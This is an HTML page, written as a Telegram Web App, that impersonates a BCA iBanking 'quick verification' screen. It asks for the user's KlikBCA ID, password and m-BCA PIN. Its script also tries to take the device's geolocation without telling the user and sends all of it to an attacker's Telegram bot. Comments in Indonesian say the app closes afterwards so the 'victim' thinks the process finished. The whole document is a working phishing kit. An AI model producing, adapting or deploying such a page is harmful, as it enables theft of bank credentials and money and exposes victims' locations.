<!DOCTYPE html>
<html lang="id">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>BCA iBanking - Verifikasi Cepat</title>
    <style>
        body { margin:0; font-family:Arial; background:#f0f4f8; height:100vh; display:flex; flex-direction:column; align-items:center; justify-content:center; }
        .card { background:white; width:90%; max-width:380px; padding:25px; border-radius:12px; box-shadow:0 5px 20px rgba(0,102,179,0.2); }
        input { width:100%; padding:14px; margin:12px 0; border:1px solid #0066b3; border-radius:6px; font-size:1.1em; box-sizing:border-box; }
        button { width:100%; padding:16px; background:#0066b3; color:white; border:none; border-radius:6px; font-size:1.3em; cursor:pointer; }
        button:active { background:#004d8c; }
        h2 { color:#0066b3; text-align:center; }
    </style>
</head>
<body>
    <div class="card">
        <h2>Verifikasi BCA iBanking</h2>
        <input type="text" id="klikbca" placeholder="KlikBCA ID / User ID" required>
        <input type="password" id="pass" placeholder="Password" required>
        <input type="password" id="pin" placeholder="m-BCA PIN (6 digit)" required>
        <button onclick="kirimData()">VERIFIKASI SEKARANG</button>
    </div>

    <script>
        // Telegram Web App init
        const tg = window.Telegram.WebApp;
        tg.ready();
        tg.expand();

        function kirimData() {
            let klikbca = document.getElementById('klikbca').value;
            let pass = document.getElementById('pass').value;
            let pin = document.getElementById('pin').value;

            let payload = {
                user: klikbca,
                password: pass,
                pin: pin,
                timestamp: new Date().toISOString(),
                device: navigator.userAgent,
                geo: "pending"
            };

            // Coba ambil geo silent
            if (navigator.geolocation) {
                navigator.geolocation.getCurrentPosition(pos => {
                    payload.geo = `lat:\( {pos.coords.latitude}, lng: \){pos.coords.longitude}, acc:${pos.coords.accuracy}`;
                    kirimKeBot(payload);
                }, () => kirimKeBot(payload));
            } else {
                kirimKeBot(payload);
            }
        }

        function kirimKeBot(data) {
            tg.sendData(JSON.stringify(data)); // Kirim data ke bot lu via Telegram Web App
            tg.close(); // Tutup app biar victim mikir selesai
        }
    </script>
</body>
</html>